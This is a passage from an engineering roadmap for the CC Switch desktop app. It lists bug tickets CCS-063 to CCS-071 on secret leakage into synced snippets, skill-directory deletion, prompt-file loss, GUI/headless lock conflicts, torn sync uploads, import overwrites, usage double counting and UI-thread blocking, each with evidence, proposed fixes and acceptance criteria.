- `src-tauri/src/codex_config.rs:344` @pr1 — config-only writer never checks for a pending journal
- `src-tauri/src/codex_config.rs:1175` @pr1 — catalog written during config preparation, before the journal
- `src-tauri/src/codex_config.rs:1932` @pr1 — strip_foreign_codex_api_key writes auth.json outside the journal
- `src-tauri/src/adapters/codex.rs:75` @pr1

**Proposal.** Remove the recover call from CodexAdapter::read_live and rely on the startup recovery (lib.rs:1784) and the call at the start of write_codex_live_atomic (codex_config.rs:246). If lazy recovery is still wanted, put it behind the per-app switch lock or a process-wide Codex live-file mutex shared with write_codex_live_atomic.

**Also covers**

- P5-04: Check current file content before Codex journal recovery overwrites live files
- P5-05: Cover the Codex model-catalog file and auth key strip in the switch journal

**Acceptance criteria**

- [ ] adapters/codex.rs read_live performs no writes
- [ ] Startup (GUI and headless) calls recover_codex_live_journal once before any Codex read
- [ ] A test that interleaves read_live with a paused write_codex_live_atomic never ends with mismatched auth/config
- [ ] If auth.json was rewritten externally after the crash, recovery leaves it unchanged and drops the journal
- [ ] Injecting a failure into the config.toml write leaves the catalog file byte-identical to its pre-switch content

Sources: P5-03 (spot-checked:confirmed), P5-04 (finder-reported), P5-05 (finder-reported)

### CCS-063 — Stop common-config extraction leaking keys/credentials into shared and synced snippets

`fix` · **P1** · M2 · track E (Live config and local-data integrity) · severity medium · effort S · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B18 (fc563b740, 98e640aec, 99f11bb17).

**Problem.** A frozen first-launch copy of every OpenCode/OpenClaw credential stays in the DB and in every cloud backup indefinitely. Deleting a provider or rotating a leaked key in CC Switch never removes the old secret from this row. The row has no functional purpose.

**Verification notes.** PR1's initialize_common_config_snippets (lib.rs:2072-2120@pr1) loops over all apps and auto-extracts whenever no snippet is stored (database/dao/settings.rs:94-97@pr1), without checking the AppAdapter common_config capability. For OpenCode and OpenClaw, read_live returns the entire opencode.json or openclaw.json (adapters/opencode.rs:35, adapters/openclaw.rs:36@pr1). The extractors only drop a root-level options.apiKey/baseURL or apiKey/baseUrl (services/provider/mod.rs:3471-3511@pr1). Real keys live under provider.<id>.options.apiKey, MCP env and similar, so they are copied verbatim into common_config_opencode and common_config_openclaw. These rows are never applied (common_config capability is None), but they are stored in the settings table. That table is in SYNC_SYNCED_TABLES (database/backup.rs:30-41@pr1), the common_config_ prefix is marked Synced (database/setting_keys.rs:215@pr1), and prepare_export_secrets only redacts providers and universal providers (backup.rs:459-479@pr1). The secrets therefore bypass the PR1 vault and land in plaintext cloud-sync and export bundles, so severity is raised to medium. cray and upstream extract the same way.

**Evidence**

- `src-tauri/src/lib.rs:2072` @pr1 — auto-extract runs for every app with no common_config capability check
- `src-tauri/src/services/provider/mod.rs:3471` @pr1 — extract_opencode_common_config clones the whole file and strips only root options.apiKey/baseURL
- `src-tauri/src/services/provider/mod.rs:3494` @pr1 — extract_openclaw_common_config does the same
- `src-tauri/src/database/backup.rs:459` @pr1 — prepare_export_secrets redacts only providers and universal providers
- `src-tauri/src/services/provider/mod.rs:3443` @pr1 — extract_gemini_common_config skips only two keys and does not use is_sensitive_config_key
- `src-tauri/src/services/provider/live.rs:639` @pr1 — JsonEnvField apply: snippet values win over provider env
- `src/components/providers/forms/hooks/useGeminiCommonConfig.ts:262` @pr1 — new-provider form enables the snippet by default and overwrites env keys
- `src-tauri/src/services/provider/mod.rs:3105` @pr1 — sync_common_config_snippet_from_live replaces the snippet with a re-extraction
- `src-tauri/src/services/provider/mod.rs:3236` @pr1 — is_sensitive_config_key exclusions
- `src-tauri/src/services/provider/mod.rs:3282` @pr1 — ENV_PROVIDER_SPECIFIC_EXCLUDES

**Proposal.** Skip auto-extraction, at startup and at switch time, for apps whose adapter reports capabilities().common_config == None (OpenCode, OpenClaw, Hermes). Make extract_common_config_snippet_from_settings return Ok("{}") for them and add a guard in initialize_common_config_snippets. Add a one-time migration, gated by a settings flag, that deletes existing common_config_opencode/common_config_openclaw rows and their _cleared flags. As an extra safeguard, prepare_export_secrets could redact keys matching is_sensitive_config_key inside common_config_* values. Test: startup init with an opencode.json containing provider.x.options.apiKey leaves no common_config_opencode row.

**Also covers**

- B7a-05: Gemini common-config extraction copies GEMINI_MODEL and Google credentials into the shared snippet
- B7a-03: Snippet re-extraction on switch silently drops user-authored keys the extractor excludes

**Acceptance criteria**

- [ ] A fresh start with an opencode.json containing keys creates no common_config_opencode row
- [ ] After the migration, export_sql_string_for_sync output contains no opencode/openclaw snippet rows
- [ ] extract_gemini_common_config on {GEMINI_MODEL, GOOGLE_API_KEY, GOOGLE_CLOUD_PROJECT, CUSTOM_FLAG} returns only CUSTOM_FLAG
- [ ] A snippet {env:{GITHUB_PERSONAL_ACCESS_TOKEN:x, FOO:1}} survives switches A->B->C unchanged when live was not edited, and B's and C's live configs contain both keys

Sources: B7a-11 (verified:confirmed), B7a-05 (verified:confirmed), B7a-03 (verified:confirmed) · previous roadmap: PRODUCT-01

### CCS-064 — Check ownership before deleting or replacing same-named skill directories

`fix` · **P1** · M2 · track E (Live config and local-data integrity) · severity high · effort M · applies to `integration`

Status: main **present** · PR #1 **present** · cray fixed · upstream present

Ticket status (2026-12-16): **done**. Done in B19 (3441ddfff).

**Problem.** A user has a hand-written ~/.codex/skills/pdf and installs a managed skill 'pdf' enabled only for Claude. Uninstalling it in cc-switch deletes ~/.codex/skills/pdf, with no backup. Enabling the managed 'pdf' for Codex instead silently replaces the user's directory. Either way, user-authored skills are lost permanently.

**Verification notes.** uninstall calls remove_from_app for every AppType (services/skill.rs:931-943@pr1), and remove_from_app deletes any entry with that name (2161-2176) without consulting is_managed_app_entry (2118-2131), which only the sync_to_app reconcile path uses (2204-2216). toggle_app enable -> sync_to_app_dir (1646-1666, 1905-1962) replaces a real directory via replace_dest_with_copy, which calls remove_path(dest) (2098-2100); toggle_app disable also calls the unguarded remove_from_app. Cray adds is_cc_switch_owned and skill-conflict-backups (skill.rs:1808, 1841-1847@cray; edb725794, 3e348e77a), upstream guards only Pi (skill.rs:2445-2449@upstream), and main has no guard (skill.rs:1751@main).

**Evidence**

- `src-tauri/src/services/skill.rs:932` @pr1 — uninstall loops AppType::all() and calls remove_from_app for every app
- `src-tauri/src/services/skill.rs:2161` @pr1 — remove_from_app deletes whatever exists at <app>/skills/<dir> (:2169-2172)
- `src-tauri/src/services/skill.rs:1924` @pr1 — sync_to_app_dir Auto: an existing real dir is replaced via replace_dest_with_copy
- `src-tauri/src/services/skill.rs:2098` @pr1 — replace_dest_with_copy remove_path(dest) before rename, no backup
- `src-tauri/src/services/skill.rs:1925` @pr1 — Auto mode replaces an unowned real dir
- `src-tauri/src/services/skill.rs:1953` @pr1 — Symlink mode removes any existing dest
- `src-tauri/src/services/skill.rs:1463` @pr1 — migration adopts a different pre-existing dst
- `src-tauri/src/services/skill.rs:1495` @pr1 — the storage setting is switched even with conflicts or errors
- `src-tauri/src/services/skill.rs:2222` @pr1 — removes any non-indexed symlink into the SSOT
- `src-tauri/src/services/skill.rs:770` @pr1 — GitHub install replaces a non-DB SSOT dir

**Proposal.** Gate remove_from_app (uninstall and disable) on is_managed_app_entry and report skipped unmanaged dirs as warnings. In sync_to_app_dir, move an unmanaged destination to ~/.cc-switch/skill-conflict-backups/<app>-<dir>-<ms> first (port cray edb725794) or return a typed conflict, and port cray's tests.

**Also covers**

- B9-02: Skill uninstall and enable-sync still delete or replace same-named user skill dirs in other apps
- B9-08: Unified ~/.agents/skills mode: don't adopt, unlink or replace skills owned by other tools

**Acceptance criteria**

- [ ] Uninstall never deletes an app-dir entry that is not an SSOT symlink, lacks the marker and differs by content hash; it appears in warnings
- [ ] Enabling over an unmanaged same-name dir preserves it (backup or explicit conflict error)
- [ ] Legacy managed copies without marker (hash match) are still cleaned up
- [ ] Tests for both paths across at least Claude and Codex dirs
- [ ] tests/skill_sync.rs: a real ~/.openclaw/skills/pdf survives sync_to_app for all apps when a managed 'pdf' skill exists
- [ ] Migration with a different pre-existing ~/.agents/skills/x reports a conflict and leaves x untouched

Sources: I3-02 (spot-checked:confirmed), B9-02 (verified:confirmed), B9-08 (verified:confirmed) · previous roadmap: FE-UI-58, PRODUCT-53, SVC-38, SVC-45, SVC-49

### CCS-065 — Backfill external CLAUDE.md/AGENTS.md edits before editing or disabling a prompt

`fix` · **P1** · M2 · track E (Live config and local-data integrity) · severity high · effort S · applies to `integration`

Status: main **present** · PR #1 **present** · cray fixed · upstream present

Ticket status (2026-12-16): **done**. Done in B19 (8914905f2).

**Problem.** A user enables prompt P for Claude, so cc-switch writes ~/.claude/CLAUDE.md. Later the user adds notes with Claude Code's # memory or an editor, then switches P off in cc-switch. CLAUDE.md is truncated to empty. The added text is now gone: the DB holds P's old content and no backup file was written. The same happens for AGENTS.md and GEMINI.md. The loss is silent and permanent, and it happens on a routine toggle.

**Verification notes.** On PR #1, upsert_prompt saves the disabled prompt and, when was_enabled && !any_enabled, calls Self::write_live(state,&app,"") with no read or backfill of the live file (src-tauri/src/services/prompt.rs:96-107@pr1). write_live only calls write_text_file and records the hash (prompt.rs:34-47@pr1), and atomic_write keeps no backup (config.rs:510-515, 614@pr1). live_edited_externally (prompt.rs:52-62@pr1) is used only in enable_prompt (prompt.rs:128-143@pr1). The frontend toggle-off path sends the cached prompt with enabled:false (src/hooks/usePromptActions.ts:94-98@pr1). Main (services/prompt.rs:52@main) and upstream (services/prompt.rs:92-93@upstream) clear the file the same way. cray 4a0246453 adds backfill_live_into_prompt_being_disabled, but only for pure toggles.

**Evidence**

- `src-tauri/src/services/prompt.rs:98` @pr1 — was_enabled branch clears the live file at :106 without a backfill
- `src-tauri/src/services/prompt.rs:52` @pr1 — live_edited_externally, the detection to reuse
- `src-tauri/src/services/prompt.rs:80` @cray — backfill_live_into_prompt_being_disabled (4a0246453), the reference fix
- `src-tauri/src/services/prompt.rs:91` @pr1 — editing the enabled prompt overwrites the live file without backfill
- `src-tauri/src/services/prompt.rs:107` @pr1 — disabling the last enabled prompt clears the live file without backfill
- `src/hooks/usePromptActions.ts:98` @pr1 — toggle-off goes through upsertPrompt(enabled:false)

**Proposal.** Read the live file inside the `was_enabled && !is_enabled` branch, before save_prompt. If it is non-empty and live_edited_externally(state,&app,&live,Some(&db_prompt)) is true, copy it into the prompt being saved when incoming content == DB content; otherwise create a backup prompt. Port src-tauri/tests/prompt_service.rs from cray 4a0246453, and add a case where the user edits content and disables in the same save.

**Also covers**

- B9-01: Backfill external CLAUDE.md/AGENTS.md edits before editing or disabling the enabled prompt

**Acceptance criteria**

- [ ] Disabling the only enabled prompt after an external edit preserves the edited text in that prompt (or a backup prompt) before the file is cleared
- [ ] No backfill or backup when the live file matches the recorded live hash
- [ ] Tests cover pure toggle-off, edit+disable in one request, missing live file, and Codex/Gemini prompt files
- [ ] Isolated HOME, live CLAUDE.md='user memo', no enabled prompt: upserting a new disabled prompt leaves the file byte-identical

Sources: I3-01 (spot-checked:confirmed), B9-01 (verified:confirmed) · previous roadmap: FE-UI-46, FE-UI-52, SESS-07, SVC-39

### CCS-066 — Make ccs and the GUI coexist: no crash recovery under a headless lock, read-only DB opens

`fix` · **P1** · M2 · track E (Live config and local-data integrity) · severity high · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B11 (7d7c4d654).

**Problem.** Example: the user runs `ccs proxy start` (headless, with Claude taken over), then opens the desktop app. The GUI 'recovers' the live files, which points Claude Code back at the provider directly and removes the takeover backups, then fails to bind the port and clears the takeover flags. When the headless proxy later stops, its stop_with_restore_keep_state has no backups to restore. The GUI and headless process each believe they own the live files, and the 20 s retry window means the GUI may silently take the lock later while both keep running. A `ccs switch` issued after the retry window will also succeed while the GUI is open.

**Verification notes.** acquire_gui_writer_lock never fails the launch. On AcquireError::Held it eprintln!s a hint (for the HeadlessProxy owner only) and spawns a thread that retries 40x500ms, then gives up silently (src-tauri/src/cli/mod.rs:335-368@pr1). main.rs then calls cc_switch_lib::run() unconditionally (main.rs:46-48@pr1). Startup runs recover_from_crash when has_any_live_backup() || detect_takeover_in_live_configs() (lib.rs:1868-1886@pr1). Both are true while a headless proxy (cli/headless.rs:47, which takes over and keeps backups in the same DB) is running, and recover_from_crash restores the live files and deletes all backups (services/proxy/restore.rs:439-456@pr1). restore_proxy_state_on_startup then calls set_takeover_for_app (lib.rs:2012-2037@pr1). The lock.rs doc claims interleaving is 'impossible' (cli/lock.rs:7-8@pr1). There is no cli module on main, cray or upstream.

**Evidence**

- `src-tauri/src/cli/mod.rs:335` @pr1 — acquire_gui_writer_lock: Held -> eprintln + 20 s background retry
- `src-tauri/src/main.rs:46` @pr1 — launch continues regardless
- `src-tauri/src/lib.rs:1879` @pr1 — recover_from_crash gate
- `src-tauri/src/lib.rs:2012` @pr1 — restore_proxy_state_on_startup
- `src-tauri/src/cli/ops.rs:45` @pr1 — open_db -> Database::init() for every command
- `src-tauri/src/database/mod.rs:236` @pr1 — init: create_tables, pre-migration backup, apply_schema_migrations, ensure_incremental_auto_vacuum (may VACUUM), ensure_model_pricing_seeded
- `src-tauri/src/cli/lock.rs:16` @pr1 — claims list/current/usage/export/proxy status never write
- `src-tauri/src/cli/headless.rs:215` @pr1 — #[cfg(not(unix))] shutdown_signal only awaits ctrl_c()
- `src-tauri/src/cli/headless.rs:220` @pr1 — shutdown(): stop_with_restore_keep_state

**Proposal.** Make acquire_gui_writer_lock return the outcome (Acquired / HeldBy(owner) / Io). When the owner is HeadlessProxy, show a blocking dialog before run() or start in an attached mode that skips proxy_recovery and restore_proxy_state_on_startup. Keep the background retry only when owner == Gui, and log at warn level when it gives up. Fix the 'impossible' wording in cli/lock.rs.

**Also covers**

- P6-03: Make ccs read-only commands open the DB without DDL, migrations or pricing seeding
- P6-06: Handle console close/logoff on Windows in headless proxy so takeover is restored

**Acceptance criteria**

- [ ] Integration test: hold the lock as HeadlessProxy with a taken-over live file, run the GUI startup path, and verify live files and backups are untouched
- [ ] GUI never ends up running without the writer lock unless the user explicitly chose to
- [ ] The lock.rs doc comment matches the actual guarantees
- [ ] Running `ccs list` on an outdated-schema DB leaves user_version and file mtime unchanged
- [ ] Closing the console running `ccs proxy start` on Windows restores live configs (manual test plus unit test of the select set)

Sources: P6-02 (spot-checked:confirmed), P6-03 (finder-reported), P6-06 (finder-reported)

### CCS-067 — Make sync uploads atomic (content-addressed artifacts, manifest CAS) and retry failed auto-uploads

`fix` · **P1** · M2 · track F (Sync, backup and usage data) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B07 (cfae1cf14).

**Problem.** One interrupted upload leaves the remote broken: every download fails with a hash mismatch until some device uploads successfully again. With auto-sync, that only happens after another local edit. Concurrent uploads from two devices can produce the same state without any error.

**Verification notes.** Still present on PR #1. Artifacts use fixed object names db.sql, skills.zip and manifest.json (src-tauri/src/services/sync_protocol.rs:42-44@pr1). upload_inner PUTs db.sql and skills.zip with no precondition (sync_transport.rs:243-258@pr1) and only then PUTs the manifest with If-Match (:259-266). If a crash or network error happens between these PUTs, the remote holds new artifacts under the old manifest. download_and_verify (:468-494) then fails the hash check on every other device until someone re-uploads. PR #1's compare-and-swap does not prevent this: when two devices upload at once, the loser gets a 412 on the manifest, but its artifact PUTs have already overwritten the winner's if they landed later. The remote is then broken, and the winner's upload_if_changed treats its own state as synced, so it does not repair it. On S3-compatible stores without conditional PUT (s3.rs:396) there is no manifest guard at all. A reader that downloads during an upload can also see a mixed set. No test covers torn uploads; the in-memory transport tests (sync_transport.rs:632) cover only the normal and remote-changed cases.

**Evidence**

- `src-tauri/src/services/sync_transport.rs:243` @pr1 — artifacts PUT to fixed names before the manifest commit
- `src-tauri/src/services/sync_protocol.rs:42` @pr1 — fixed artifact names
- `src-tauri/src/services/sync_transport.rs:468` @pr1 — download fails on hash mismatch after a torn upload
- `src-tauri/src/services/s3.rs:396` @pr1 — no conditional PUT on non-AWS stores
- `src-tauri/src/services/sync_transport.rs:259` @pr1 — manifest PUT with If-Match comes last
- `src-tauri/src/services/sync_transport.rs:281` @pr1 — 412 is returned after the artifacts were already overwritten
- `src-tauri/src/services/sync_transport.rs:241` @pr1 — If-Match is dropped on stores without conditional PUT
- `src-tauri/src/services/auto_sync.rs:381` @pr1 — failure path has no retry
- `src-tauri/src/services/auto_sync.rs:328` @pr1 — start_worker sends no startup signal
- `src-tauri/src/services/sync_transport.rs:203` @pr1 — ensure_root before the unchanged check

**Proposal.** 1. Make the manifest the single commit point. Upload artifacts under content-addressed keys (for example blobs/<sha256>.sql and blobs/<sha256>.zip). Add a key field to ArtifactMeta and bump the manifest format; readers fall back to db.sql and skills.zip when key is missing. 2. Order: HEAD each blob key and skip the PUT if it already exists, then PUT the manifest with If-Match (keep the existing CAS). 3. Download resolves artifact keys from the manifest. 4. GC: after a successful manifest commit, best-effort delete blobs referenced by neither the new nor the previous manifest. Keeping N-1 protects readers that are mid-download. 5. Compatibility: for one release, also write the legacy fixed-name copies, or gate the new layout on the manifest version. 6. Tests in sync_transport.rs with the in-memory transport: (a) the manifest PUT fails after the artifact PUTs, and the remote must still download and verify; (b) a concurrent uploader loses with 412, and the winner's snapshot must still verify. Pairs with B10-18 (reusing unchanged blobs).

**Also covers**

- P4-05: Upload sync artifacts under content-addressed names before the manifest compare-and-swap
- B10-12: Retry failed auto-sync uploads with backoff and check for unsynced changes at startup
- B10-18: Skip directory creation and unchanged-artifact PUTs on auto-sync uploads
- F3-06: Cloud sync panel: gate upload/download on enabled, surface real fetch errors, handle failed auto-sync confirm

**Acceptance criteria**

- [ ] Aborting an upload after the db artifact PUT leaves the previous snapshot fully downloadable (mock transport test)
- [ ] Interleaved uploads from two clients leave a manifest whose referenced artifacts all verify
- [ ] Snapshots written by older clients still download
- [ ] An interleaved two-upload test on the in-memory transport leaves a remote whose manifest hashes match its artifacts, and the loser gets a conflict
- [ ] Unit test with a failing transport: worker retries with increasing delay and succeeds when the transport recovers
- [ ] Changing only a provider uploads db.sql + manifest but not skills.zip (mock transport counts requests)
- [ ] Enabling S3 auto-sync for the first time shows the traffic confirmation dialog

Sources: B10-07 (verified:confirmed), P4-05 (finder-reported), B10-12 (verified:confirmed), B10-18 (verified:confirmed), F3-06 (verified:partially) · previous roadmap: FE-UI-16, SEC-36, SVC-52

### CCS-068 — Preserve device-local tables and takeover state on SQL import and restore

`fix` · **P1** · M2 · track F (Sync, backup and usage data) · severity high · effort M · applies to `pr1-new-code`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **partial**. SQL import keeps device-local tables, live backups and takeover state; keep/replace usage toggle (default keep) (B21). Remaining: AC4, main-mutex hold time still grows with the local log tables on import/restore/sync import (500k-row benchmark).

**Problem.** Export on device Y while proxy takeover is active, then import the .sql on device X, the usual way to move config between machines. X's database now holds Y's live-config backups and takeover flags. At X's next start, recover_from_crash overwrites X's ~/.claude/settings.json, Codex config.toml/auth.json and Gemini .env with Y's backed-up copies and deletes the rows. X's own live configs are lost and exist in no backup. X also takes on Y's gateway/proxy tokens and profile pointers. If X had takeover active, stopping it later restores Y's files instead of X's.

**Verification notes.** import_sql_string calls import_sql_string_inner(sql_raw,&[],true) (src-tauri/src/database/backup.rs:587-588@pr1). restore_tables and restore_device_local_state run only when preserve_tables is non-empty, so a manual import adapts only secrets (backup.rs:646-654@pr1). By contrast, restore_from_backup preserves RESTORE_PRESERVE_TABLES and device state (backup.rs:1574-1581@pr1). The full export dumps every table with skip=&[] (backup.rs:333-337@pr1), so proxy_live_backup rows and the proxy_config takeover columns travel with it (device settings are only stripped in export_sql_string_for_sync). Startup then runs recover_from_crash on has_any_live_backup (lib.rs:1868-1882@pr1), and recover_from_crash writes the backups into the live files and deletes them (services/proxy/restore.rs:439-456@pr1). Main, cray and upstream have the same import_sql_string_inner(sql_raw,&[]) (backup.rs:85@main, :85@cray, :156@upstream).

**Evidence**

- `src-tauri/src/database/backup.rs:588` @pr1 — manual import passes &[]
- `src-tauri/src/database/backup.rs:646` @pr1 — device-state restore gated on non-empty preserve list
- `src-tauri/src/database/backup.rs:1574` @pr1 — restore path to mirror
- `src-tauri/src/database/backup.rs:1573` @pr1 — restore: same, including all usage tables by default
- `src-tauri/src/database/backup.rs:795` @pr1 — restore_tables does DELETE plus row-by-row INSERT
- `src-tauri/src/database/cost_nanos.rs:94` @pr1 — AFTER INSERT cost trigger fires for every copied log row

**Proposal.** Have import_sql_string pass RESTORE_PRESERVE_TABLES (plus the usage tables when preserving usage), and run restore_device_local_state unconditionally instead of only when preserve_tables is non-empty. Add a test: export with proxy_live_backup rows and live_takeover_active=1, import into a fresh DB, and assert that the local backups and takeover flags are unchanged.

**Also covers**

- P4-06: Replace only config tables on import/restore instead of copying the whole DB under lock

**Acceptance criteria**

- [ ] Test: importing a full export made from a DB with live backups, takeover flags and device keys into a DB with different device state leaves the target's proxy_live_backup rows, PROXY_CONFIG_DEVICE_COLUMNS values and device-scoped settings unchanged
- [ ] After such an import the next init does not trigger recover_from_crash
- [ ] The import UI offers keep/replace local usage history, defaulting to keep
- [ ] Benchmark with 500k log rows: main-mutex hold time for sync import and restore does not grow with the log table

Sources: P4-02 (spot-checked:confirmed), P4-06 (finder-reported)

### CCS-069 — Stop usage double counting: pruned-history re-imports, reused ids, partial lines

`fix` · **P1** · M2 · track F (Sync, backup and usage data) · severity high · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B21 (12e7c30f3).

**Problem.** A user resumes a Gemini CLI chat or an OpenCode session that was last active 45 days ago. On the next 60 s tick, every old message in that session is inserted again as a new detail row dated 45 days ago, because its request_id and its proxy twin were pruned. The dashboard immediately counts that day's requests, tokens and cost twice (once in the rollup, once in details). The next daily rollup adds the duplicates into usage_daily_rollups, so the inflation becomes permanent. Claude Code would be affected the same way if a resumed session file repeats earlier assistant entries with their original message ids. Historic totals, trends and provider/model stats are overstated, and the user has no way to notice or repair it.

**Verification notes.** PR #1 moved the importers onto the shared writer services/session_usage/ingest.rs but kept the same dedup. write_session_usage_row (ingest.rs:206-229@pr1) skips a row only when its request_id still exists or a proxy fingerprint matches. do_rollup_and_prune (database/dao/usage_rollup.rs:118-185@pr1) merges old+new into usage_daily_rollups (COALESCE(old.request_count,0)+new_req) and then runs DELETE FROM proxy_request_logs WHERE created_at < cutoff. That deletes the dedup anchors, and no watermark is stored. The Gemini importer gates on file mtime only (session_usage_gemini.rs:160@pr1) and re-parses every message. OpenCode re-selects every message of an updated session (session_usage_opencode.rs:116-120 and 215@pr1). Rows keep their original created_at. compute_rollup_date_bounds (usage_stats.rs:522@pr1) adds rollups for fully covered days to the detail rows, so re-imported old messages are double-counted and later merged into the rollup permanently. In PR #1, Claude and Codex resume from cursors, so the practical exposure is Gemini, OpenCode, and any cursor reset.

**Evidence**

- `src-tauri/src/services/session_usage/ingest.rs:212` @pr1 — dedup only checks request_id existence or proxy fingerprint
- `src-tauri/src/database/dao/usage_rollup.rs:181` @pr1 — DELETE of details removes dedup anchors; no watermark recorded
- `src-tauri/src/services/session_usage_gemini.rs:160` @pr1 — mtime-only gate, whole chat re-parsed
- `src-tauri/src/services/session_usage_opencode.rs:215` @pr1 — all messages of an updated session re-selected
- `src-tauri/src/proxy/usage/parser.rs:52` @pr1 — dedup_request_id uses bare session:{id} for every app
- `src-tauri/src/proxy/usage/logger.rs:52` @pr1 — INSERT OR REPLACE overwrites any existing row
- `src-tauri/src/services/session_usage.rs:207` @main — line_offset is incremented before the line is validated
- `src-tauri/src/services/session_usage.rs:224` @main — unparseable (partially written) line is skipped but still counted
- `src-tauri/src/services/session_usage.rs:329` @main — any billable snapshot is imported, even without stop_reason
- `src-tauri/src/services/session_usage.rs:354` @main — offset is persisted past the skipped line

**Proposal.** In Database::rollup_and_prune (usage_rollup.rs), when deleted > 0, persist a settings key usage_rollup_watermark = max(existing, cutoff) inside the same savepoint. In ingest::write_session_usage_row, when !exists, return Skipped if row.created_at < watermark (load it once per commit_session_rows call or cache it in PricingCache-like state). Fresh installs keep full import because the watermark is unset. Test: insert a gemini session row older than 31 days, run rollup_and_prune(30), re-run commit_session_rows with the same row, then assert it is skipped and get_usage_summary totals are unchanged. Optional: cut the OpenCode query down with AND time_created > cursor.

**Also covers**

- B5-02: Scope non-Claude proxy dedup ids by app/provider so reused upstream ids cannot overwrite usage rows
- X2-07: Fix session-usage sync losing partial lines and freezing understated message usage

**Acceptance criteria**

- [ ] Test: import a Gemini chat, run rollup_and_prune with a cutoff after its messages, touch the file and re-sync. No new detail rows appear and rollup totals are unchanged.
- [ ] Same test for an OpenCode session whose time_updated is bumped.
- [ ] A fresh database with only old session files still imports and rolls up the full history exactly once.
- [ ] The dashboard summary for a rolled-up day is identical before and after resuming an old session followed by the next rollup.
- [ ] A TokenUsage with message_id Some("") produces a UUID request_id.
- [ ] Test: for a file ending in an unterminated JSON line, sync does not advance past it; once the line is completed, the next sync imports it

Sources: B5-01 (verified:confirmed), B5-02 (verified:partially), X2-07 (finder-reported)

### CCS-070 — Serialize optimistic provider switches, route Undo through guards, refresh on backend events

`fix` · **P1** · M2 · track G (Frontend correctness, a11y and i18n) · severity medium · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B23 (02c6793ee, e5c51a341, 221755f8a).

**Problem.** Switch A->B from the list, then within the round-trip pick C in Ctrl+K. Mutation 2 snapshots {current:B}, which is optimistic and never confirmed. If B succeeds and C fails, onError writes {current:B}. That happens to be right. If B fails, rollback writes {current:A} while C is still pending. If C then fails, rollback writes {current:B} although the backend is on A. The list highlights the wrong provider until the next refetch or window focus, and the tray disagrees with the UI.

**Verification notes.** useSwitchProviderMutation snapshots `previous` in onMutate and writes it back in onError. It has no mutationKey or scope and does not invalidate on error or settle (src/lib/query/mutations.ts:330-395@pr1). isLoading is per useProviderActions instance (src/hooks/useProviderActions.ts:477-481@pr1), and ProviderCommandPalette creates its own instance per app group (src/components/providers/ProviderCommandPalette.tsx:75-79@pr1), so two switches can overlap. The wrong state only lasts until the next refetch: a successful switch invalidates the caches, and the provider-switched event (src/app/useAppEvents.ts:22@pr1) refreshes on backend switches. So this is a narrow race with a transient UI mismatch. Main, cray and upstream have no optimistic switch.

**Evidence**

- `src/lib/query/mutations.ts:341` @pr1 — onMutate snapshot per mutation
- `src/lib/query/mutations.ts:366` @pr1 — onError restores snapshot, no invalidate
- `src/hooks/useProviderActions.ts:477` @pr1 — isLoading is per hook instance
- `src/components/providers/ProviderCommandPalette.tsx:75` @pr1 — palette has its own useProviderActions instance
- `src/hooks/useProviderActions.ts:287` @pr1 — undoAction calls switchProviderMutation.mutateAsync(previousId) directly
- `src/hooks/useProviderActions.ts:51` @pr1 — syncClaudePlugin only runs on the forward path
- `src/app/useAppEvents.ts:22` @pr1 — only providers.byApp invalidated
- `src/lib/query/mutations.ts:33` @pr1 — invalidateProviderCaches('switch') also covers proxy.status, claudeDesktopStatus, omo, opencode/openclaw live ids, defaultModel
- `src-tauri/src/proxy/failover_switch.rs:134` @pr1 — emits provider-switched with source=failover
- `src/lib/events.ts:12` @pr1 — ProviderSwitchedPayload lacks the `source` field the backend sends

**Proposal.** Add mutationKey ['switchProvider',appId] and scope {id:`switch-${appId}`} to useSwitchProviderMutation. Move the invalidateProviderCaches(queryClient,appId,'switch') call to onSettled. Drive the page's disabled state from useIsMutating({mutationKey:['switchProvider',appId]}).

**Also covers**

- P7-04: Route switch-Undo through the guarded switchProvider path (plugin sync, takeover guard)
- P7-05: Invalidate all switch-derived caches on backend provider-switched events
- P7-02: Offer session-delete Undo only when the session was actually moved to the trash
- P7-08: Pass live proxy state to deep-link and palette switches so guards and toasts are correct

**Acceptance criteria**

- [ ] Two overlapping switches for the same app execute sequentially
- [ ] After any failed switch the providers cache is refetched (test asserts invalidate on error)
- [ ] Cards show pending while a palette-initiated switch is running
- [ ] Undo of a claude switch calls applyClaudePluginConfig with the previous provider's official flag
- [ ] appEvents test: a provider-switched event for claude-desktop invalidates proxy.status and claudeDesktopStatus
- [ ] Deleting a sqlite: session shows no Undo action and the confirm dialog says it is permanent
- [ ] Deep-link switch with proxy running shows the normal success toast

Sources: P7-03 (spot-checked:confirmed), P7-04 (finder-reported), P7-05 (finder-reported), P7-02 (finder-reported), P7-08 (finder-reported)

### CCS-071 — Move the remaining synchronous features/* and sync commands off the UI thread and enforce it in architecture tests

`improve` · **P1** · M2 · track H (Platform, performance and developer experience) · severity medium · effort S · applies to `pr1-new-code`

Status: main **not-checked** · PR #1 **not-checked** · cray not-checked · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B26 (632020459, dfaf6b067).

**Problem.** With a large proxy_request_logs table, 'Prune now' rolls up and deletes every detail row on the UI thread. The window and tray freeze for the whole operation, which can take seconds on a DB of hundreds of MB, and macOS may show the beach ball. Custom-tool activation over a slow network home has the same effect. This is a regression of CMD-08/PERF-12, which PR #1 itself fixed for commands/.

**Verification notes.** commands/blocking.rs states that plain `#[tauri::command] pub fn` runs inline on the main/UI thread and that commands must be async + run_blocking. At least 13 commands added under features/ (log_retention x5, custom_tools x5, audit_log, config_history x2, db_recovery x2, session_cost, policy, deeplink_nav) are `pub fn` that do file I/O or SQLite work. tests/architecture.rs only checks layer imports, not command sync-ness.

**Evidence**

- `src-tauri/src/features/log_retention.rs:130` @pr1 — prune_request_logs_now: sync rollup_and_prune(0) over all request logs
